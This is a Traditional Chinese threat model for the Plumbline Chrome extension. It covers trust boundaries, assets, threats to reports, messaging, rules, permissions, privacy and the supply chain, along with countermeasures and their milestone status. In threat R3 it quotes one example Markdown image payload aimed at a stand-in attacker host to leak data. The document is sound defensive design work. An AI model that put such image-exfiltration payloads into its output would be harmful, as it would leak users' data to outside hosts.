# Plumbline 威脅模型

> 版本:階段 1(2026-12-06)。每個階段結束時更新。API 依據見 [chrome-api-notes.md](./chrome-api-notes.md)。

## 1. 範圍與假設

**系統**:Plumbline Chrome MV3 擴充,包含 service worker(background)、content script、popup、report 頁面、打包在套件內的規則檔。

**信任邊界**

```
┌──────────────── 受信任:擴充套件內 ────────────────┐
│ service worker ── popup ── report 頁 ── 規則(打包) │
└───────────▲─────────────────────────▲──────────────┘
            │ runtime 訊息             │ 匯出檔(Markdown/JSON)
┌───────────┴──────────┐      ┌───────┴────────────┐
│ 半受信任:content     │      │ 不受信任:報告的     │
│ script(ISOLATED)    │      │ 閱讀環境、分享對象   │
└───────────▲──────────┘      └────────────────────┘
            │ 共享 DOM
┌───────────┴───────────────────────────────────────┐
│ 不受信任:被掃描網頁、其上的第三方腳本、其他擴充 │
└───────────────────────────────────────────────────┘
```

**假設**
- A1 Chrome 本身、作業系統與使用者帳號未被入侵。若攻擊者已能修改 Chrome profile 或擴充檔案,不在防護範圍內(只能以發布檔雜湊協助偵測)。
- A2 使用者以開發者模式從官方 repo 或其發布檔載入。
- A3 被掃描網頁完全不可信,可能專門針對 Plumbline 設計。
- A4 其他已安裝擴充可能是惡意的。

## 2. 資產

| 資產 | 敏感度 | 說明 |
|---|---|---|
| 觀察到的瀏覽資料 | 高 | 頁面 URL、請求 URL、cookie 名稱與值、表單目的地 |
| 擴充清單 | 中 | 已安裝擴充與權限,可用於指紋或社交工程 |
| 規則 | 高(完整性) | 規則被改即可隱藏或捏造發現 |
| 報告 | 高(完整性與機密性) | 使用者據此做決策;可能被分享 |
| Plumbline 持有的權限 | 高 | 廣泛主機權限 + webRequest + cookies 是高價值目標 |
| 使用者信任 | 高 | 錯誤的「安全」印象本身就是傷害 |

## 3. 攻擊者

- T1 惡意網站(被掃描對象)
- T2 惡意的其他擴充
- T3 供應鏈攻擊者(npm 套件、GitHub Actions、惡意 PR)
- T4 報告的接收者或報告閱讀工具
- T5 可接觸使用者電腦的本機攻擊者(超出 A1 的部分不處理)

## 4. 威脅與對策

嚴重度為 Plumbline 自評(高 / 中 / 低),狀態欄標示對策在哪個里程碑落地。

### 4.1 報告被注入(T1 → 擴充頁面 XSS)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| R1 | 網頁在 inline script、屬性、URL、cookie 名稱中放入 HTML/JS,經 evidence 流進 report 頁造成 XSS,進而取得擴充權限 | 高 | UI 一律用 `textContent` / `createElement` 渲染,禁止 `innerHTML`、`insertAdjacentHTML`、`document.write`;ESLint 加 `no-unsanitized` 類規則;擴充頁面 CSP `script-src 'self'; object-src 'none'; base-uri 'none'`,`frame-ancestors`、`require-trusted-types-for 'script'`、`default-src 'self'` 於 M1 實測後決定是否寫入(chrome-api-notes V8);惡意 fixture 測試 | M1(CSP、lint)、M3(渲染) |
| R2 | 超長字串、深層巢狀、大量節點造成 report 頁或 SW 當機(DoS) | 中 | evidence 單筆長度上限(例如 2 KB,截斷並標註)、每頁 Finding 數上限、掃描節點數上限與時間預算 | M2 |
| R3 | 匯出 Markdown 被注入:evidence 含 `![](https://attacker/?leak=...)`,在 Markdown 檢視器中自動載入圖片外洩資料;或連結偽裝 | 高 | Markdown 匯出時所有不受信任字串放入程式碼區塊或跳脫 `` ` `` `[` `]` `(` `)` `!` `<` `>` 等字元;不輸出可自動載入的圖片語法;URL 以純文字呈現 | M3 |
| R4 | JSON 匯出被下游工具誤用(例如貼進試算表觸發公式) | 低 | JSON 由 `JSON.stringify` 產生;不提供 CSV;若日後加入 CSV,前綴 `'` 處理 `= + - @` | M3 |
| R5 | Unicode 雙向字元、同形字讓報告中的網域看起來像合法網域 | 中 | 顯示網域時同時顯示 punycode;標示含 bidi 控制字元的字串 | M3 |

### 4.2 content script 與訊息通道(T1、T2)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| C1 | 網頁(或注入同頁的其他擴充)竄改 DOM、原型、全域 API,讓 content script 取得錯誤資料或逃避偵測 | 中 | 預設只用 ISOLATED world(頁面無法改寫隔離世界的 JS 原型,但可改 DOM);報告註明「頁面可影響掃描結果」;重要判斷盡量交叉比對 webRequest 資料 | M2 |
| C2 | 網頁偵測到掃描後切換為無害內容(cloaking) | 中 | 不注入 `web_accessible_resources`(官方指出會讓擴充可被偵測);報告不宣稱「無發現即安全」;不採用 MAIN world hook(已定案) | M1、M3 |
| C3 | 網頁偽造 `window.postMessage` 冒充 content script | 中 | 不以 postMessage 作為資料通道;content script ↔ SW 只用 `chrome.runtime` 訊息 | M2 |
| C4 | 被入侵或被操弄的 content script 傳送惡意訊息給 SW(官方建議假設 content script 訊息可能被偽造) | 高 | SW 驗證 `sender.id === chrome.runtime.id`、`sender.tab`/`sender.frameId` 與掃描任務一致;所有訊息用 schema 驗證(型別、長度、列舉值);content script 無法觸發權限請求、匯出或設定變更 | M2 |
| C5 | 其他擴充送訊息給 Plumbline | 中 | 不註冊 `onMessageExternal` / `onConnectExternal`;manifest 設 `externally_connectable: { "ids": [], "matches": [] }` 明確封閉(**[待驗證]** chrome-api-notes V9) | M1 |
| C6 | 送往 content script 的資料外洩給網頁 | 中 | content script 不接收規則以外的敏感資料;不把其他分頁、cookie、擴充清單傳給 content script | M2 |

### 4.3 規則被竄改或惡意規則(T3、T5)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| G1 | 惡意 PR 新增或修改規則,隱藏特定網域或製造誤報 | 高 | 規則變更需附 fixture 與 docs 說明(CLAUDE.md 規範);CODEOWNERS 要求維護者審查 `src/rules/`;CI 比對規則數量變化並在 PR 摘要列出 | M1(CI)、M2 |
| G2 | 規則含災難性回溯的 regex(ReDoS),惡意頁面用特製內容讓掃描卡死 | 高 | 規則 schema 限制 regex 長度與特性;CI 用 safe-regex 類檢查;每條規則在 content script 內有時間預算,超時記為 info 級「規則未完成」 | M2 |
| G3 | 規則載入時被遠端替換 | 高 | 規則只從套件內載入(`chrome.runtime.getURL`),**不提供任何遠端更新**;CSP `connect-src 'self'` | M1 |
| G4 | 規則檔格式錯誤導致整體失效且無聲 | 中 | build 時以 JSON Schema 驗證;runtime 載入失敗時在報告顯示錯誤,不默默略過 | M2 |
| G5 | 本機攻擊者修改已解壓縮的擴充目錄 | 低(超出 A1) | 發布時提供 SHA-256;README 說明如何驗證 | M7 |

### 4.4 權限濫用(T1、T2、T3)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| P1 | Plumbline 若有漏洞,廣泛主機權限 + cookies + webRequest 會讓攻擊者讀取所有網站資料 | 高 | 預設只有 activeTab / storage / scripting;進階權限放 optional,使用者在 UI 中按下按鈕才請求;掃描完成提供「撤銷進階權限」並預設自動呼叫 `permissions.remove()`;不使用 `<all_urls>` 為必要權限 | M1、M4 |
| P2 | 開發過程「順手」新增權限 | 中 | CI 檢查 `manifest.json` 權限清單與 docs/permissions.md 的白名單一致,不一致即失敗 | M1 |
| P3 | 依賴套件或程式碼路徑呼叫修改型 API(cookies.set/remove、management.setEnabled/uninstall、declarativeNetRequest) | 高 | ESLint `no-restricted-properties` 禁止這些呼叫;瀏覽器 API 抽象層只暴露唯讀方法 | M1 |
| P4 | 使用者不了解進階權限的意義 | 中 | 請求前顯示說明畫面:用途、看得到什麼、何時撤銷;連到 docs/permissions.md | M4 |

### 4.5 資料外洩與隱私(T1、T4、T5)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| D1 | 擴充本身外送資料(遙測、錯誤回報、字型、CDN) | 高 | 禁止任何網路請求;CSP `connect-src 'self'`、`default-src 'self'`;所有資源打包;CI 掃描產物中的 `http(s)://` 字串並與白名單比對 | M1 |
| D2 | evidence 含敏感資料(cookie 值、session token、URL 參數中的識別碼、inline script 內的疑似金鑰與 token、電子郵件與電話等個資),使用者分享報告時外洩 | 高 | **所有 evidence 都必須經過遮罩才能離開收集端**,規則見 4.5.1;匯出前提示;報告不提供「顯示原始值」的功能 | M2(遮罩器)、M3(渲染與匯出) |
| D6 | 掃描讀到使用者正在輸入的內容(密碼、信用卡、訊息草稿) | 高 | **不讀取任何表單欄位的值**,規則見 4.5.2;ESLint 禁止在 `src/content/` 存取 `.value`、`.checked`、`.selectedOptions`、`.files`、`FormData`;fixture 測試確認已填寫的欄位值不出現在 Finding 中 | M1(lint)、M2 |
| D3 | `chrome.storage.local` 累積瀏覽紀錄 | 中 | 觀察資料存 `storage.session`(關閉瀏覽器即清除);local 只存設定;報告只在使用者按「儲存」時保留,並可一鍵清除 | M2 |
| D4 | 無痕視窗資料混入一般儲存 | 中 | 不在 manifest 設定 `incognito` 鍵(沿用預設);擴充預設不在無痕模式執行,需使用者在擴充詳細資料頁手動允許;若允許,無痕分頁的掃描資料只留在記憶體與 `storage.session`,不寫入 local(**[待驗證]** 無痕下 storage.session 的隔離行為) | M4 |
| D5 | 擴充清單本身外洩(可作為使用者指紋) | 中 | 擴充稽核結果只在 report 頁顯示與匯出,不傳給 content script | M5 |

#### 4.5.1 evidence 遮罩規則(D2)

1. 遮罩在**收集端**(content script 與 SW 的觀察模組)完成,未遮罩的原始值不寫入 storage、不進入訊息、不進入報告模型。
2. 適用於所有 evidence 來源,沒有例外:cookie 值、URL 查詢參數與 fragment、請求與回應標頭值、inline script 與 inline handler 摘錄、HTML 屬性值、`data-*` 屬性。
3. 一律遮罩的型態:
   - cookie 值、`Authorization` / `Set-Cookie` 等標頭值:只保留長度。
   - 疑似金鑰或 token(符合已知前綴格式、JWT 三段式結構、長度與熵超過門檻的 base64 / 十六進位字串):保留前 4 字元與長度,其餘以 `…` 取代。
   - 疑似個資(電子郵件、電話、身分證字號或信用卡格式的數字串):保留型態標籤,例如 `[email]`、`[phone]`,不保留內容。
   - URL:保留 scheme、主機、路徑;查詢參數保留名稱,值依上述規則處理。
4. inline script 摘錄只取觸發規則的片段與前後有限字元,先遮罩再截斷。
5. 遮罩器是單一共用模組,有獨立測試;新增 evidence 來源時必須經過它(型別上以「已遮罩字串」的品牌型別強制)。
6. 遮罩是盡力而為的啟發式,無法保證辨識所有敏感資料;報告匯出前固定提示使用者自行檢查。

#### 4.5.2 表單欄位(D6)

- 不讀取:`input.value`、`textarea.value`、`select` 的選取值、`checked` 狀態、`files`、`contenteditable` 元素的文字內容、`FormData`。
- 只讀取:欄位的 `type`、`name`、`autocomplete` 屬性、是否隱藏,以及表單的 `action` 目的地與 `method`。
- HTML 原始碼中寫死的 `value="…"` 屬性(例如 hidden 欄位的預設值)視為不受信任的 evidence,同樣不收集其值,只記錄「存在預設值」與長度。

### 4.6 供應鏈(T3)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| S1 | 惡意或被入侵的 npm 套件進入產物 | 高 | runtime 依賴盡量為零;devDependencies 鎖版本(`package-lock.json`)、`npm ci`;Dependabot 或手動審查升級;產物不含 `node_modules` 未用程式碼 | M1 |
| S2 | GitHub Actions 被替換 | 中 | Actions 釘選 commit SHA;`permissions: contents: read`;不使用 `pull_request_target` | M1 |
| S3 | 建置產物與原始碼不一致 | 中 | 建置可重現(固定 Node 版本);發布附 SHA-256;M7 評估 provenance | M7 |
| S4 | 混淆或 minify 讓審查困難 | 低 | 不混淆;production build 保留可讀輸出或附 sourcemap(CLAUDE.md:不混淆) | M1 |

### 4.7 錯誤的安全感(T1)

| ID | 威脅 | 嚴重度 | 對策 | 里程碑 |
|---|---|---|---|---|
| F1 | 使用者把「沒有發現」理解成「安全」 | 高 | UI 與報告固定顯示「掃描範圍與限制」區塊,內容見 4.7.1;不使用「安全」「無威脅」字樣 | M3 |
| F2 | 推測性結論被當成事實 | 中 | Finding 必填 confidence;suspected / likely 一律在標題前加「疑似」;rules-guide 規定每條規則的信心等級依據 | M2、M3 |
| F3 | 受限模式看不到完整網路請求卻未告知 | 中 | 報告的「掃描範圍與限制」標明本次分析模式與可能遺漏的部分(4.7.1) | M3 |

#### 4.7.1 報告的「掃描範圍與限制」必備內容

每份報告(畫面、Markdown、JSON 匯出)都包含:

1. **本次分析模式**,二擇一:
   - **受限模式**:只使用 DOM 與 Performance API(activeTab)。
   - **完整觀察模式**:使用者已授權 webRequest 與主機權限。
2. **本次使用的權限**與掃描時間、頁面 URL(已遮罩查詢參數)。
3. **可能遺漏的部分**,依實際情況列出:
   - Resource Timing 緩衝區達到上限時:上限筆數,以及「之後載入的資源未列入」。
   - 未掃描的框架清單(跨網域 iframe、無法注入的框架),只列出其 `src` 主機。
   - 受限模式下:看不到 HttpOnly cookie、回應標頭、失敗或被重新導向的請求。
   - 規則因時間預算未完成的項目。
4. 固定聲明:報告只描述掃描當下可觀察的證據,沒有發現不代表安全。

## 4.8 對策落地狀態

### 階段 1(M1)已落地

| 對策 | 威脅 | 實作 | 如何驗證 |
|---|---|---|---|
| 擴充頁面 CSP,含 Trusted Types | R1、D1、G3 | `public/manifest.json` | 已在 Chromium 實測(chrome-api-notes V8);`check:manifest` |
| 禁止 HTML 字串注入的 lint 規則 | R1 | `eslint.config.js` | `npm run lint` |
| 封閉外部訊息通道 | C5 | manifest `externally_connectable: { ids: [] }` 加 lint 禁止 external 監聽器 | 已實測(V9);`check:manifest` |
| 訊息格式驗證、只接受擴充頁面的指令 | C4 | `src/shared/messages.ts`、`src/background/index.ts` | 單元測試;實測內容腳本偽造的指令被忽略 |
| 不宣告 `web_accessible_resources` | C2 | `check:manifest` 禁止該鍵 | `check:manifest` |
| 權限白名單 | P1、P2 | `scripts/check-manifest.mjs` | CI |
| 禁止修改型 Chrome API;API 只能經抽象層呼叫 | P3 | `eslint.config.js`、`src/shared/browser/` | `npm run lint` |
| 禁止讀取表單欄位值(lint 部分) | D6 | `eslint.config.js`(`src/content/`) | `npm run lint`;fixture 測試待 M2 |
| 禁止對外連線 | D1 | CSP `connect-src 'self'`;lint 禁用 `fetch` 等;`check:dist` 掃描遠端網址 | 已實測;CI |
| 規則只從套件內載入,格式錯誤直接報錯 | G3、G4 | `src/rules/loader.ts` | 單元測試 |
| 規則與敏感路徑需維護者審查 | G1 | `.github/CODEOWNERS` | 需在 repo 設定中啟用分支保護才會強制(手動) |
| 零 runtime 相依、鎖定版本、`npm ci` | S1 | `package.json`、`package-lock.json` | `check:manifest` |
| Actions 釘選 commit SHA、唯讀權限 | S2 | `.github/workflows/ci.yml` | 檢視工作流程檔 |
| 不混淆、不壓縮、不出 sourcemap | S4 | `vite.config.ts`、`check:dist` | 直接閱讀 `dist/` |
| Finding 欄位長度與數量上限 | R2 | `src/shared/finding.ts` | 單元測試 |

### 尚未落地

R3、R4、R5(匯出與顯示,M3);C1、C3、C6、G2、D2、D3(掃描與遮罩,M2);P4、D4(M4);D5(M5);F1、F2、F3(M3);G5、S3(M7)。

## 5. 殘餘風險

- 網頁可在掃描前移除證據,或只對特定使用者呈現惡意內容;Plumbline 只能報告掃描當下看到的內容。
- 擴充稽核只能讀中繼資料,無法看到其他擴充的程式碼與實際行為。
- Chrome 本身的 API 行為變更可能讓觀察範圍縮小;以 docs/chrome-api-notes.md 的待驗證清單追蹤。

## 6. 維護

- 新增模組、權限、匯出格式或訊息類型時,必須更新本文件對應章節。
- 每個里程碑的驗收包含「本文件對策狀態更新」。
